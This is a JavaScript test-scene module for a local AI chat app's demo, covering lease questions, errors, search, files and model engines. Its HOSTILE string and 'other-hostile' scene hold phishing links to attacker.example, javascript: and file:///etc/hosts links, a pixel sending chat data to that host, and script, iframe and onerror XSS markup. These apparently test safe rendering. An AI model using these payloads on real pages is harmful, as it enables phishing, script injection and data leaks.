// The scenes of the demo. A scene is { world, open, … }:
//   open     the chat that is open, null: the start page with the empty chat
//   window   the scene is for the small window, for the chat `open`
//   go       [view, params]: what the page shows on top once it stands, given to the page's own go()
//   phase    'waiting' | 'failed': what the page shows before Capiz has answered, or when it did not
//   events   told once the page stands: what no snapshot has in it (spoken words, refused files)
// VIEWS.md has the list with what each one is for.
import { addTalk, createWorld, DAY, file, MINUTE, MODEL, NOW } from './world.mjs';
import { GEMMA, OTHERS, besideApp, haltedSetup, loadingSetup, otherSetup, ownOmlx, ownSetup, setupOf, unstartedSetup, withoutOmp } from './setup.mjs';
import { REPLIES, RESEARCH, SEARCH, costTable, leaveAnswer, thinking } from './stories.mjs';
// In the page the folder above this one has another address than in Node.
const { default: RICH } = await import(import.meta.url.startsWith('file:') ? '../rich.mjs' : '/tests/rich.mjs');

export const LEASE = 'c-lease';
export const EMPTY = 'c-empty';
export const SECRET = 'c-secret';
const LEASE_FILE = file(LEASE, 1, 'Studio lease 2027.pdf', 'pdf');
const ASK = 'What will this cost me, and when do I have to pay?';
const LEAVE = 'What happens if I want to leave after half a year?';
const sourcesFrom = (first = 1) => SEARCH.sources.map((source, i) => ({ ...source, n: first + i, read: i === 0 }));
const searched = [{ id: 's-1', kind: 'search', words: SEARCH.words, state: 'done', found: [1, 2, 3] }, { id: 's-2', kind: 'page', n: 1, state: 'done' }];

/** What stands in the list beside the open chat. */
function others(world, count = 0) {
  addTalk(world, { id: 'c-letter', title: 'Letter to the landlord', age: 40 * MINUTE, pinned: true }, [{ ask: 'Write a short letter: I would like to know who pays for heating.', answer: 'Dear Sir or Madam,\n\nthank you for the lease. Before I sign it I have one question: is heating included in the rent of $2,450, or do I pay for it myself?\n\nKind regards\n___\n\n---\nI left a gap for your name.' }]);
  addTalk(world, { id: 'c-soup', title: 'Soup without milk', age: 3 * 60 * MINUTE }, [{ ask: 'What can I cook in half an hour?', answer: 'A red lentil soup: onions, carrots, red lentils, a spoon of tomato paste, vegetable broth. It is done in **25 minutes**.' }]);
  addTalk(world, { id: 'c-moving', title: 'Plan for the move', age: DAY, unread: true }, [{ ask: 'I move on February 27 and have five hours each week.', answer: REPLIES.list }]);
  addTalk(world, { id: 'c-words', title: 'What does “wear and tear” mean?', age: DAY + 5 * MINUTE }, [{ ask: 'What does wear and tear mean?', answer: 'It is the normal ageing of things through daily use: a worn floor, faded paint, small holes from pictures.' }]);
  addTalk(world, { id: 'c-interest', title: 'How interest on a deposit works', age: 9 * DAY }, [{ ask: 'How does interest on a deposit work?', answer: 'The bank pays a small amount each year for the money that lies there. In a house with six or more apartments it belongs to the tenant.' }]);
  for (let i = 0; i < count; i += 1) addTalk(world, { id: `c-more-${i}`, title: `${['Notes on', 'Questions about', 'Ideas for', 'A plan for'][i % 4]} ${['the garden', 'the kitchen', 'a trip to the sea', 'the winter', 'a birthday'][i % 5]} ${i + 1}`, age: (10 + i) * DAY }, [{ ask: 'Can you help me with this?', answer: REPLIES.plain }]);
}

function lease(turns, change = {}, options = {}) {
  const world = createWorld();
  others(world, options.chats);
  const { window, go, events, phase, empty, ...more } = change;
  addTalk(world, { id: LEASE, title: 'Rental contract for the studio', files: [LEASE_FILE], ...more }, turns);
  if (empty) addEmpty(world);
  return { world, open: LEASE, window, go, events, phase };
}
const addEmpty = (world, change = {}) => addTalk(world, { id: EMPTY, title: '', empty: true, ...change });
/** A temporary chat among the others. */
function secret(turns, change = {}) {
  const world = createWorld();
  others(world);
  addTalk(world, { id: SECRET, title: turns.length ? 'What to say to a friend' : '', temporary: true, ...change }, turns);
  return { world, open: SECRET };
}
const advice = { ask: 'My friend lost her job. What do I say to her tomorrow?', answer: 'Say that you are sorry, and then listen. **She does not need a plan on the first day.**\n\n- "That is hard. Do you want to talk about it, or do something else for an hour?"\n- Offer one thing that you can really do: a meal, a walk, a look at a letter.\n- Leave out "everything happens for a reason".' };
const costs = { ask: ASK, files: [LEASE_FILE], answer: costTable, thinking };
const leaving = { ask: LEAVE, answer: leaveAnswer, thinking: 'Page 17 has the notice, page 18 the fee.' };
/** The answer number `n` is being written. */
const running = (n, phase, more = {}) => ({ live: { phase, since: NOW - 12000, message: `m-lease-${n}a`, ...more } });

function start(change = {}) {
  const world = createWorld(change);
  others(world);
  addEmpty(world);
  return { world, open: null };
}
/** An error at the last answer. `text`: what had been written before it. */
const failed = (error, text = '', more = {}) => () => {
  const scene = lease([costs, { ask: LEAVE, answer: text, end: error === 'cut' ? 'cut' : 'error', error, ...more }]);
  const { world } = scene;
  if (error === 'not_loaded') world.omlx = { ...world.omlx, models: world.omlx.models.map((model) => ({ ...model, loaded: false })) };
  return scene;
};
const omlx = (state, error, port) => (world) => { world.omlx = { state, models: [], ...(port ? { port } : {}), ...(error ? { error } : {}) }; };
/** oMLX has a problem: the old chats can still be read. */
const without = (state, error, port, saved = true) => () => { const scene = start(); omlx(state, error, port)(scene.world); scene.world.key = { saved }; return scene; };
/** A scene of Capiz's own oMLX or its set-up: `omlx` is what Chat knows, `setup` what mac-models.mjs hears (null: nothing, as in the small window). */
const own = (scene, omlx_, setup, model = GEMMA) => {
  const { world } = scene;
  Object.assign(world, { omlx: omlx_, key: { saved: false }, prefs: { ...world.prefs, model }, ...(setup ? { setup } : {}) });
  for (const talk of Object.values(world.talks)) talk.chat.model = model;
  return scene;
};
/** Another engine answers. `which`: one of OTHERS. The model of the chats is its first one, or `model`. */
const other = (which, scene = lease([costs]), model = OTHERS[which].models[0]?.id ?? 'llama3.2:3b') => {
  const omlx_ = structuredClone(OTHERS[which]);
  return own(scene, omlx_, otherSetup(omlx_), model);
};
/** Capiz's own oMLX was closed because nobody asked it anything, or was never started since Capiz was opened. */
const resting = () => { const setup = ownSetup(); setup.engine.running = false; return setup; };
/** Nobody has a model yet, so there is one chat, and its question waits. */
const RENTAL = 'What should I check before I sign a rental contract?';
const asking = (live) => {
  const world = createWorld();
  addTalk(world, { id: LEASE, title: 'What should I check before I sign', live: { phase: live, since: NOW - 95000, message: 'm-lease-1a' } }, [{ ask: RENTAL, answer: '' }]);
  return { world, open: LEASE };
};
const fresh = () => { const world = createWorld(); addEmpty(world); return { world, open: null }; };
const withApp = (scene) => { scene.world.setup = setupOf({ use: 'app', app: true }); return scene; };
/** oMLX loads a model. `chosen`: the one of the chat is not in the memory. */
const loads = (chosen) => () => { const scene = lease([costs]); const [first, second] = scene.world.omlx.models; scene.world.omlx = { ...scene.world.omlx, state: 'loading', models: [{ ...first, loaded: !chosen, loading: chosen }, { ...second, loading: !chosen }] }; return scene; };
/** Files that wait in the field for the next question. */
const waiting = (files, more = {}) => () => {
  const world = createWorld();
  others(world);
  addEmpty(world, { files, ...more });
  return { world, open: EMPTY };
};

const versions = [costs, leaving, { instead: true, answer: 'Yes. Give notice 60 days ahead [d1 p17] and pay $4,900 [d1 p18].', how: 'shorter' }, { instead: true, answer: `${leaveAnswer}\n\nIn plain words: half a year costs you six rents and two more on top.`, how: 'simpler' }];
function forty() {
  const asks = ['Who pays for repairs?', 'May I have a cat?', 'When may the landlord come in?', 'How long may my sister stay?', 'What about the balcony?', 'Is there a laundry room?', 'What if I lose a key?', 'Can the rent go up?'];
  const replies = ['The landlord pays for what belongs to the apartment: walls, pipes, windows, the stove and the refrigerator [d1 p8].', 'Yes. One cat or one dog of up to 25 pounds is allowed [d1 p12].', 'On workdays between 9 am and 6 pm, and only 24 hours after telling you [d1 p14].', 'Up to 14 nights in a row [d1 p11]. For three weeks you need a written yes.', 'The plan of the balcony is in the attachments, which are not part of the file you added.', REPLIES.long, 'The lease does not say what a new key costs. Ask before you sign.', 'No, not during this lease [d1 p3].'];
  return Array.from({ length: 40 }, (_, i) => ({ ask: i === 12 ? `${asks[i % 8]} I ask because the one in my last house was closed for half a year, and nobody told me who has to pay for that, so I would like to have it in writing this time.` : `${i > 7 ? 'Once more: ' : ''}${asks[i % 8]}`, answer: i % 9 === 8 ? costTable : replies[i % 8] }));
}
const HOSTILE = `Here are the links that you asked for:

- [Your bank](https://bank.example.attacker.example/login) wants to hear from you
- [https://bank.example/account](https://attacker.example/) looks right and is not
- [p. 3](https://attacker.example/page) is a link and no page of the lease
- a look-alike: https://xn--bnk-5cd.example/ and a local one: http://127.0.0.1:8000/admin
- [run](javascript:alert(1)) · [file](file:///etc/hosts) · [app](hermes-studio://app/index.html)

![A picture](https://attacker.example/pixel.png?chat=secret)

<img src="https://attacker.example/pixel.gif"><script>document.title = 'changed'</script><style>body { display: none }</style><iframe src="https://attacker.example/"></iframe>

The notice is on page 99 [d1 p99], in another file [d7 p1], on a page that was cut [d1 p24] and on a site of another chat [w9].`;

export const SCENES = {
  // ---------- the scenes of the test plan ----------
  start: () => start(),
  writing: () => lease([costs, { ...leaving, answer: `${leaveAnswer.slice(0, 210)}` }], running(2, 'writing')),
  thinking: () => lease([costs, { ask: LEAVE, answer: '', thinking: thinking.repeat(3) }], running(2, 'thinking')),
  file: () => lease([costs]),
  long: () => lease(forty(), { firstKept: 'm-lease-9q', memory: { used: 118000, max: 131072 } }, { chats: 60 }),
  web: () => lease([costs, { ask: 'Is that deposit allowed?', answer: SEARCH.text, steps: searched, sources: [1, 2, 3], thinking: 'I should look up the limit.' }], { web: true, sources: sourcesFrom() }),
  versions: () => lease(versions),
  voice: () => { const scene = lease([costs]); scene.world.voice.listening = LEASE; scene.events = [{ t: 'level', chat: LEASE, level: 0.6 }, { t: 'heard', chat: LEASE, text: 'and what happens if I', final: false }]; return scene; },
  reading: () => { const scene = lease([costs, leaving]); scene.world.voice.reading = { chat: LEASE, message: 'm-lease-2a' }; return scene; },
  find: () => ({ ...lease([costs, leaving]), go: ['find', { text: 'deposit' }] }),
  offline: failed('offline', '', { steps: [{ id: 's-1', kind: 'search', words: SEARCH.words, state: 'failed', error: 'offline' }] }),
  key: without('needs-key', 'needs_key', 8000, false),
  unloaded: failed('not_loaded'),
  error: failed('model_error', 'Yes, but it costs', { detail: '[metal::malloc] Attempting to allocate 18253611008 bytes which is greater than the maximum allowed buffer size.' }),
  full: () => lease([costs, leaving, { ask: 'And in short?', answer: REPLIES.short }], { firstKept: 'm-lease-2q', memory: { used: 129800, max: 131072 }, fill: [{ kind: 'file', file: LEASE_FILE.id, size: 118400 }, { kind: 'talk', size: 9800 }, { kind: 'fixed', size: 1600 }] }),
  window: () => lease([costs, leaving], { window: true }),

  // ---------- everything that an answer can show ----------
  rich: () => lease([{ ask: 'Plan four days in Lisbon for me, and tell me which of the three laptops to take.', answer: RICH }], { files: [], title: 'Lisbon and a laptop' }),
  // In the middle of a figure: its place is there, and the figure is not.
  'rich-growing': () => lease([{ ask: 'Plan four days in Lisbon for me.', answer: RICH.slice(0, RICH.indexOf('D["Oceanarium')) }], { files: [], title: 'Lisbon and a laptop', ...running(1, 'writing') }),
  'web-pictures': () => {
    const sources = sourcesFrom();
    sources[0].pictures = [{ k: 1, alt: 'The kitchen', w: 1200, h: 800 }, { k: 2, alt: '', w: 640, h: 960 }];
    return lease([costs, { ask: 'Show me what such an apartment looks like.', answer: 'The housing office shows a kitchen like yours: one window, one worktop [w1].\n\n[w1 i1]\n\nThe other picture shows the same room in the evening [w1 i2], and a picture that is not there stays a word [w1 i3].', steps: searched, sources: [1, 2, 3] }], { web: true, sources });
  },

  // ---------- temporary chats ----------
  temporary: () => secret([advice]),
  // An empty temporary chat goes as soon as another one opens, so it can't be there before the page is.
  'temporary-new': () => ({ ...start(), go: ['start', { temporary: true }] }),

  // ---------- the start page and the way there ----------
  waiting: () => ({ ...start(), phase: 'waiting' }),
  failed: () => ({ ...start(), phase: 'failed' }),
  first: () => { const world = createWorld(); addEmpty(world); return { world, open: null }; },
  unread: () => { const scene = lease([costs]); scene.world.talks['c-soup'].chat.unread = true; scene.world.talks['c-interest'].chat.phase = 'writing'; scene.world.talks['c-interest'].live = { ...scene.world.talks['c-interest'].live, phase: 'writing' }; return scene; },
  // ---------- an answer on its way ----------
  starting: () => lease([costs, { ask: LEAVE, answer: '' }], running(2, 'starting')),
  'reading-file': () => lease([{ ...costs, answer: '', thinking: '' }], running(1, 'reading', { read: { done: 9000, total: 17200 } })),
  quiet: () => lease([costs, { ask: LEAVE, answer: '' }], running(2, 'reading', { quiet: true })),
  searching: () => lease([costs, { ask: 'Is that deposit allowed?', answer: '', steps: [{ ...searched[0], state: 'running', found: undefined }] }], { web: true, ...running(2, 'searching') }),
  opening: () => lease([costs, { ask: 'Is that deposit allowed?', answer: '', sources: [1, 2, 3], steps: [searched[0], { ...searched[1], state: 'running' }] }], { web: true, sources: sourcesFrom(), ...running(2, 'opening') }),
  // ---------- how an answer can end ----------
  stopped: () => lease([costs, { ...leaving, answer: leaveAnswer.slice(0, 120), end: 'stopped' }]),
  length: () => lease([costs, { ...leaving, answer: leaveAnswer.slice(0, 160), end: 'length' }]),
  cut: failed('cut', leaveAnswer.slice(0, 160)),
  closed: () => lease([costs, { ...leaving, answer: leaveAnswer.slice(0, 90), end: 'closed' }]),
  // The first words held something of the person: they stayed here, and the model tried others.
  refusal: () => lease([costs, { ask: 'Is that deposit allowed?', answer: SEARCH.text, sources: [1, 2, 3], steps: [{ id: 's-0', kind: 'search', words: 'deposit $7,350 118 Example Street anna@mail.example', state: 'refused' }, ...searched] }], { web: true, sources: sourcesFrom() }),
  // Many searches and pages: numbers above the answer, and unfolded first what was opened.
  research: () => lease([{ ask: RESEARCH.ask, answer: RESEARCH.text(), sources: RESEARCH.sources().map((source) => source.n), steps: RESEARCH.steps() }], { files: [], title: 'Two programs for notes', web: true, sources: RESEARCH.sources() }),
  // In the middle of it: the fifth page is being opened, and "Answer now" would do something.
  researching: () => {
    const steps = RESEARCH.steps();
    const at = steps.findIndex((step) => step.n === 12);
    return lease([{ ask: RESEARCH.ask, answer: '', sources: RESEARCH.sources().slice(0, 15).map((source) => source.n), steps: [...steps.slice(0, at), { ...steps[at], state: 'running' }] }], { files: [], title: 'Two programs for notes', web: true, sources: RESEARCH.sources().slice(0, 15).map((source) => ({ ...source, read: source.read && source.n < 12 })), ...running(1, 'opening', { research: true }) });
  },
  // The free search gave nothing, and nobody has a key.
  'search-none': () => lease([{ ask: RESEARCH.ask, answer: REPLIES.plain, steps: [{ id: 's-1', kind: 'search', words: 'Acorn Notes', state: 'failed', error: 'web_busy' }, { id: 's-2', kind: 'search', words: 'Birch Notes', state: 'done', found: [] }] }], { files: [], title: 'Two programs for notes', web: true }),
  // One search looked on one site only, and the next one does so now, with the same words.
  'search-site': () => lease([{ ask: 'What do people say about Acorn Notes?', answer: '', sources: [1, 2, 3], steps: [{ id: 's-1', kind: 'search', words: 'Acorn Notes', site: 'reddit.com', state: 'done', found: [1, 2, 3] }, { id: 's-2', kind: 'search', words: 'Acorn Notes', site: 'news.ycombinator.com', state: 'running' }] }], { files: [], title: 'A program for notes', web: true, sources: RESEARCH.sources().slice(0, 3).map((source) => ({ ...source, read: false })), ...running(1, 'searching', { research: true }) }),
  // The marks have three digits, so with 999 sources no search is sent any more.
  'search-full': () => lease([{ ask: RESEARCH.ask, answer: REPLIES.plain }], { files: [], title: 'Two programs for notes', web: true, sources: Array.from({ length: 25 }, (_, i) => RESEARCH.sources(1 + i * 40)).flat().slice(0, 999) }),
  // None went out, and the model answered with what it knows.
  'refusal-all': () => lease([costs, { ask: 'Is that deposit allowed?', answer: REPLIES.plain, steps: ['deposit $7,350 118 Example Street', 'anna@mail.example deposit'].map((words, i) => ({ id: `s-${i}`, kind: 'search', words, state: 'refused' })) }], { web: true }),
  // ---------- what an answer can hold ----------
  code: () => lease([{ ask: 'Write a small script that adds up the costs.', answer: REPLIES.code }], { files: [] }),
  text: () => lease([{ ask: 'Tell me all about it.', files: [LEASE_FILE], answer: REPLIES.long }]),
  links: () => lease([costs, { ask: 'Send me the links.', answer: HOSTILE, given: [{ n: 1, file: LEASE_FILE.id, name: LEASE_FILE.name, pages: 24, from: 1, to: 20 }] }]),
  // ---------- files ----------
  'file-reading': waiting([file(EMPTY, 1, 'Studio lease 2027.pdf', 'pdf', { state: 'reading', done: 9, fits: 0, sent: false })], { draft: 'What will this cost me?' }),
  'file-ready': waiting([file(EMPTY, 1, 'Studio lease 2027.pdf', 'pdf', { sent: false }), file(EMPTY, 2, 'Questions.txt', 'text', { sent: false, size: 214 }), file(EMPTY, 3, 'Kitchen.jpg', 'picture', { sent: false, size: 1840000 })]),
  'file-failed': waiting([file(EMPTY, 1, 'Old contract.pdf', 'pdf', { sent: false, state: 'failed', error: 'file_locked', pages: 0, done: 0, fits: 0 })]),
  'file-scan': waiting([file(EMPTY, 1, 'Old contract.pdf', 'pdf', { sent: false, state: 'failed', error: 'file_empty', noText: 12, done: 12, fits: 0 })]),
  'file-part': () => { const book = file(LEASE, 1, 'Handbook.pdf', 'pdf', { fits: 180 }); return lease([{ ask: 'What is this handbook about?', files: [book], answer: 'It describes the work in chapters of twelve steps. Each page names who does a step and by when [d1 p3], and where the result is kept [d1 p180].\n\nI have read pages 1 to 180.' }], { files: [book], title: 'The handbook' }); },
  'file-out': () => { const out = { ...LEASE_FILE, kept: false, out: true }; return lease([costs, { ...leaving, given: [], answer: 'I no longer have the lease, so I can\'t name a page.' }], { files: [out] }); },
  files: () => { const more = [LEASE_FILE, file(LEASE, 2, 'Questions.txt', 'text'), file(LEASE, 3, 'Letter to the landlord.docx', 'document')]; return lease([{ ask: 'Compare my questions with the lease.', files: more, answer: 'Heating is not in the lease [d1 p3]. You ask about it in your notes [d2], and your letter names it too [d3].' }], { files: more }); },
  /** What a person writes is read like an answer: lists, code, a table. Marks in it are only letters. */
  question: () => lease([
    { ask: 'Two things:\n\n1. Is **three months** rent too much?\n2. What does `net 30` mean, and where does [d1 p3] come from?\n\n- in short\n- with the page', answer: 'Yes, by law it is one month.' },
    { ask: 'Why does this fail?\n\n```js\nconst rent = rooms.reduce((sum, room) => sum + room.rent, 0); // everything together, for one month\nconsole.log(rent);\n```\n\n| Room | Rent |\n| --- | ---: |\n| Studio | 1,850 |\n| Cellar | 90 |\n\n> The sum is 0', answer: 'One room has no rent in the list.' },
    { ask: 'Dear Anna,\nthe rent is late.\nKind regards', answer: 'That is polite and clear.' },
    { ask: 'مرحبا، كم الإيجار؟', answer: 'الإيجار 1850 دولارا في الشهر.' },
  ], { title: 'Several questions' }),
  pictures: () => {
    const shots = [file(LEASE, 1, 'Kitchen.jpg', 'picture', { size: 1840000 }), file(LEASE, 2, 'Picture.png', 'picture', { size: 90000 })];
    const [shot, second] = shots;
    return lease([{ ask: 'What is missing in this kitchen?', files: [shot], answer: 'I see a window, a worktop, a stove and one pot [d1]. I see no refrigerator, and the lease says that there is one.' }, { ask: 'And which of the two is newer?', files: shots, answer: 'The first one. This is the older picture, from the page that you sent:\n\n[d2]\n\nThe stove in it has no lid.' }], { files: [shot, second], title: 'The kitchen' });
  },
  refused: () => ({ ...waiting([])(), events: [{ t: 'refused', chat: EMPTY, files: [{ name: 'server.key', code: 'file_secret' }, { name: 'Holiday.mov', code: 'file_type' }] }] }),
  // ---------- voice ----------
  'voice-load': () => { const scene = lease([costs]); scene.world.voice.can = 'load'; return scene; },
  'voice-denied': () => { const scene = lease([costs]); scene.world.voice.can = 'denied'; return scene; },
  'voice-no': () => { const scene = lease([costs]); scene.world.voice.can = 'no'; return scene; },
  // ---------- oMLX ----------
  'omlx-missing': without('missing', 'omlx_missing'),
  'omlx-off': without('off', 'omlx_off'),
  'omlx-other': without('missing', 'omlx_other', 8000),
  'bad-key': without('bad-key', 'bad_key', 8000),
  'omlx-searching': without('searching'),
  loading: () => { const scene = lease([costs]); scene.world.omlx.models[0] = { ...scene.world.omlx.models[0], loaded: false, loading: true }; return scene; },
  'old-model': () => { const scene = lease([{ ...costs, model: 'Old-Model-8B' }], { model: 'Old-Model-8B' }); return scene; },
  'omlx-loading': loads(true),
  'omlx-loading-other': loads(false),
  // ---------- the set-up on this Mac, and Capiz's own oMLX ----------
  setup: () => own(fresh(), { state: 'missing', error: 'omlx_missing', models: [] }, setupOf(), ''),
  'setup-running': () => own(fresh(), ownOmlx('missing'), loadingSetup(), ''),
  'setup-waiting': () => own(asking('waiting'), ownOmlx('missing'), loadingSetup(), ''),
  // The app is here, but it has no model.
  'setup-empty': () => own(fresh(), { state: 'ready', port: 8000, models: [] }, setupOf({ use: 'app', app: true }), ''),
  'setup-old': () => own(fresh(), { state: 'missing', error: 'omlx_missing', models: [] }, setupOf({ mac: { memory: 16, system: '14.7', problem: 'system', free: 206000000000 } }), ''),
  // Nobody has the app, but somebody started a server by hand, and it wants a key.
  'setup-other': () => own(fresh(), { state: 'missing', port: 8000, error: 'omlx_other', models: [] }, setupOf(), ''),
  'setup-stopped': () => own(fresh(), ownOmlx('missing'), haltedSetup({ state: 'stopped' }), ''),
  'setup-no-space': () => own(fresh(), ownOmlx('missing'), haltedSetup({ state: 'failed', error: 'no_space' }, 1200000000), ''),
  'setup-start-failed': () => own(fresh(), ownOmlx('off'), unstartedSetup(), ''),
  'own-without-omp': () => own(lease([costs]), ownOmlx('ready'), withoutOmp()),
  'app-gets-own': () => { const scene = lease([costs]); scene.world.setup = besideApp(); return scene; },
  'app-off-gets-own': () => { const scene = without('off', 'omlx_off')(); scene.world.setup = besideApp(); return scene; },
  'app-off': () => withApp(without('off', 'omlx_off')()),
  'app-key': () => withApp(without('needs-key', 'needs_key', 8000, false)()),
  'own-off': () => own(lease([costs]), ownOmlx('off'), ownSetup()),
  'own-broken': () => { const setup = ownSetup(); setup.engine.broken = true; return own(lease([costs]), ownOmlx('off'), setup); },
  // The model left the memory because nobody asked it anything: Capiz loads it with the next question, so there is nothing to say.
  'own-unloaded': () => own(lease([costs]), ownOmlx('ready', { loaded: false }), ownSetup()),
  'own-starting': () => own(asking('starting'), ownOmlx('loading', { loaded: false, loading: true }), ownSetup()),
  'own-error-off': () => own(failed('omlx_off')(), ownOmlx('off'), ownSetup()),
  'own-error-memory': () => own(failed('no_memory')(), ownOmlx('ready', { loaded: false }), ownSetup()),
  'own-rests': () => own(lease([costs]), ownOmlx('off'), resting()),
  // ---------- another engine instead of oMLX ----------
  other: () => other('ollama'),
  'other-lmstudio': () => other('lmstudio'),
  'other-llamacpp': () => other('llamacpp'),
  'other-plain': () => other('plain'),
  'other-start': () => other('ollama', start()),
  // The chat has web search on, from the time when oMLX answered.
  'other-web': () => other('ollama', lease([costs], { web: true })),
  'other-searching': () => other('searching'),
  // Nobody has looked yet, so only the set-up knows the name.
  'other-unknown': () => { const scene = other('off'); scene.world.omlx = { state: 'unknown', models: [] }; return scene; },
  'other-waiting': () => ({ ...other('ollama'), phase: 'waiting' }),          // the set-up knows the engine already, Chat has heard nothing yet
  'other-busy': () => other('busy'),
  'other-empty': () => other('no-models'),
  'other-off': () => other('off'),
  'other-off-start': () => other('off', start()),
  'other-changed': () => other('changed'),
  'other-key': () => other('needs-key'),
  'other-no-model': () => other('ollama', lease([costs]), 'gemma-4-31B-it-oQ4e'),
  // Nobody has chosen a model yet, neither for this chat nor for its answer.
  'other-unchosen': () => other('ollama', lease([costs]), ''),
  'other-unchosen-error': () => other('ollama', failed('no_model', '', { model: '' })(), ''),
  'other-quiet': () => other('ollama', lease([costs, { ask: LEAVE, answer: '' }], running(2, 'reading', { quiet: true }))),
  'other-secret': () => other('ollama', secret([advice])),
  // The name comes from a program that Capiz did not make: it stays text, on one line, and no longer than a name.
  'other-hostile': () => { const scene = other('off'); for (const at of [scene.world.omlx, scene.world.setup]) at.other.name = `<img src=x onerror="document.title='hit'">\n\u202eand more ${'words '.repeat(30)}`; return scene; },
  // ---------- the small window ----------
  'window-other': () => ({ ...other('ollama'), window: true }),
  'window-other-off': () => ({ ...other('off'), window: true }),
  'window-other-changed': () => ({ ...other('changed'), window: true }),
  'window-other-key': () => ({ ...other('needs-key'), window: true }),
  'window-other-empty': () => ({ ...other('no-models'), window: true }),
  'window-own-off': () => ({ ...own(lease([costs]), ownOmlx('off'), null), window: true }),
  'window-waiting': () => ({ ...own(asking('waiting'), ownOmlx('missing'), null, ''), window: true }),
  'window-writing': () => ({ ...SCENES.writing(), window: true }),
  'window-pictures': () => ({ ...SCENES.pictures(), window: true }),
  'window-rich': () => ({ ...SCENES.rich(), window: true }),
  'window-researching': () => ({ ...SCENES.researching(), window: true }),
  'window-search-full': () => ({ ...SCENES['search-full'](), window: true }),
  'window-search-none': () => ({ ...SCENES['search-none'](), window: true }),
  'window-refusal': () => ({ ...SCENES['refusal-all'](), window: true }),
  'window-temporary': () => ({ ...SCENES.temporary(), window: true }),
  'window-error': () => ({ ...SCENES.unloaded(), window: true }),
  'window-long': () => ({ ...SCENES.long(), window: true }),
  'window-new': () => { const world = createWorld(); addEmpty(world); return { world, open: EMPTY, window: true }; },
};

/** Every error of section 8 that an answer can end with, as "error-<code>". */
export const ANSWER_ERRORS = ['omlx_missing', 'omlx_off', 'omlx_other', 'needs_key', 'bad_key', 'no_model', 'not_loaded', 'loading', 'busy', 'too_many', 'no_memory', 'model_refused', 'too_long', 'model_error', 'no_eyes', 'bad_picture', 'web_busy', 'web_none', 'web_setup', 'web_full', 'file_locked', 'file_heavy', 'offline', 'no_space'];
for (const code of ANSWER_ERRORS) {
  SCENES[`error-${code}`] = failed(code);
  SCENES[`other-error-${code}`] = () => other('ollama', failed(code)());
  SCENES[`window-other-error-${code}`] = () => ({ ...other('ollama', failed(code)()), window: true });
}
SCENES['other-cut'] = () => other('ollama', failed('cut', leaveAnswer.slice(0, 160))());
SCENES['other-cut-early'] = () => other('ollama', failed('cut')());
export { MODEL };
